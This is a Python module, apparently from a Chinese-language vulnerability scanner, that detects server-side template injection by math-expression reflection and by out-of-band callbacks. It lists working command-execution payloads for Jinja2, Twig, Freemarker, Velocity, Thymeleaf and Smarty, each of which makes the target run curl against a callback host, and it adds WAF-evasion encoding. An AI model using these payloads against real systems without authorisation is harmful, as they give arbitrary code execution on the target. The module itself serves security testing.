"""服务器端模板注入(SSTI)检测POC"""

import urllib.parse
from typing import Optional

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_CRITICAL, SEVERITY_HIGH


class SSTIPOC(BasePOC):
    tags = ["rce", "ssti"]
    name = "服务器端模板注入(SSTI)"
    severity = SEVERITY_CRITICAL
    category = "代码执行漏洞"

    # 使用独特的大数运算，结果几乎不可能正常出现在网页中
    UNIQUE_EXPR = "{{999988*999988}}"
    UNIQUE_RESULT = str(999988 * 999988)  # "999976000144"

    # 常见触发SSTI的参数名
    PARAMS = [
        "name", "template", "render", "tpl", "page", "view",
        "content", "file", "view", "fragment", "id", "layout",
        "module", "print", "preview", "format",
    ]

    # OOB 盲检测 payload（不同模板引擎的命令执行语法）
    OOB_PAYLOADS = [
        # Jinja2 / Flask
        ("{{config.__class__.__init__.__globals__['os'].popen('curl {oob_url}').read()}}", "Jinja2 os.popen"),
        ("{{request.application.__globals__.__builtins__.__import__('os').popen('curl {oob_url}').read()}}", "Jinja2 request"),
        # Twig / PHP
        ("{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('curl {oob_url}')}}", "Twig exec"),
        # Freemarker / Java
        ("<#assign ex=\"freemarker.template.utility.Execute\"?new()>${{ex(\"curl {oob_url}\")}}", "Freemarker Execute"),
        # Velocity / Java
        ("#set($e=\"java.lang.Runtime\".getRuntime().exec(\"curl {oob_url}\"))", "Velocity Runtime"),
        # Thymeleaf / Spring
        ("__${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec(\"curl {oob_url}\").getInputStream()).next()}__", "Thymeleaf RCE"),
        # Smarty / PHP
        ("{php}exec('curl {oob_url}');{/php}", "Smarty exec"),
        # 通用
        ("{{''.__class__.__mro__[1].__subclasses__()[40]('curl {oob_url}',shell=True,stdout=-1).communicate()}}", "Jinja2 subprocess"),
    ]

    async def check(self) -> Optional[bool]:
        """
        SSTI检测逻辑：
        1. 对每个参数，先发送正常值获取基线响应
        2. 再发送独特表达式 {{999988*999988}}，得到唯一结果 "999976000144"
        3. 该结果几乎不可能自然出现在正常网页中
        4. 多重验证都通过才报漏洞（内容类型变化、响应长度异常、状态码不同）
        """
        # WAF 检测 → 生成 Ghost Bits 编码变体
        expressions = [self.UNIQUE_EXPR]
        if self.http.waf_detected:
            try:
                expressions.extend(self.encode_payload(self.UNIQUE_EXPR))
            except Exception:
                pass

        for param in self.PARAMS:
            # 对该参数发送正常值，获取基线
            baseline_url = f"{self.target.url}?{param}={urllib.parse.quote('normal_value_xyz')}"
            baseline_resp = await self.http.get(baseline_url)
            baseline_text = baseline_resp.get("text", "") if baseline_resp else ""
            baseline_ct = baseline_resp.get("headers", {}).get("content-type", "") if baseline_resp else ""
            baseline_status = baseline_resp.get("status", 200) if baseline_resp else 200

            for expr in expressions:
                # 发送表达式（可能经过 Ghost Bits 编码）
                encoded = urllib.parse.quote(expr)
                test_url = f"{self.target.url}?{param}={encoded}"
                resp = await self.http.get(test_url)
                if not resp:
                    continue
                text = resp.get("text", "")
                status = resp.get("status", 0)
                ct = resp.get("headers", {}).get("content-type", "")

                # 响应与基线高度相似 → 未触发SSTI
                if status == baseline_status and len(text) > 0 and text == baseline_text:
                    continue

                # 严格检测：独特结果必须出现在响应中，且在基线中不存在
                if self.UNIQUE_RESULT in text and self.UNIQUE_RESULT not in baseline_text:
                    # 额外验证1：内容类型异常
                    ct_changed = ct != baseline_ct and baseline_ct != ""
                    # 额外验证2：响应长度明显不同
                    len_diff = abs(len(text) - len(baseline_text))
                    len_abnormal = len_diff > max(len(baseline_text) * 0.1, 50)
                    # 额外验证3：状态码不同
                    status_diff = status != baseline_status

                    if ct_changed or len_abnormal or status_diff:
                        self.logger.add_result(ScanResult(
                            module="漏洞扫描", name=self.name, severity=self.severity,
                            target=test_url,
                            detail=f"参数 {param} 存在SSTI，服务器对模板语法进行了计算（唯一表达式验证）",
                            evidence=f"Payload: {expr}\n"
                                    f"响应包含唯一计算结果: {self.UNIQUE_RESULT}\n"
                                    f"基线长度: {len(baseline_text)}, 响应长度: {len(text)}, 差异: {len_diff}\n"
                                    f"基线Content-Type: {baseline_ct}, 响应Content-Type: {ct}",
                            solution="用户输入绝对不能拼接到模板引擎，严格使用白名单渲染；升级模板框架到最新版本",
                            request_raw=resp.get("request_raw", ""),
                            response_raw=resp.get("response_raw", ""),
                        ))
                        return True

        # OOB 盲检测
        if self.http.oob:
            return await self._check_oob()
        return None

    async def _check_oob(self) -> Optional[bool]:
        """使用 OOB 反连平台检测盲 SSTI"""
        oob = self.http.oob
        token = oob.generate_token(prefix="ssti")
        await oob.register(token, ttl=120)
        oob_url = oob.get_http_url(token)
        self.logger.log(f"[SSTI] OOB 盲检测: token={token}")

        for param in self.PARAMS:
            for template, desc in self.OOB_PAYLOADS:
                payload = template.format(oob_url=oob_url)
                encoded = urllib.parse.quote(payload)
                test_url = f"{self.target.url}?{param}={encoded}"
                try:
                    await self.http.get(test_url, timeout=10)
                except Exception:
                    pass

        self.logger.log("[SSTI] 等待 OOB 回调 (最多30s)...")
        entry = await oob.poll(token, timeout=30, interval=2)

        if entry and entry.hit_count > 0:
            records = entry.records
            sources = ", ".join(set(r.source_ip for r in records))
            protocols = ", ".join(set(r.protocol for r in records))
            self.logger.add_result(ScanResult(
                module="漏洞扫描",
                name=f"{self.name}(OOB盲检测)",
                severity=self.severity,
                target=self.target.url,
                detail="目标存在盲 SSTI 漏洞（OOB 反连确认）",
                evidence=(
                    f"OOB 收到来自 {sources} 的回调（协议: {protocols}），"
                    f"命中 {entry.hit_count} 次。Token: {token}\n"
                    f"说明目标模板引擎执行了用户输入中的系统命令。"
                ),
                solution="用户输入绝对不能拼接到模板引擎；使用白名单渲染；升级模板框架",
            ))
            return True
        return None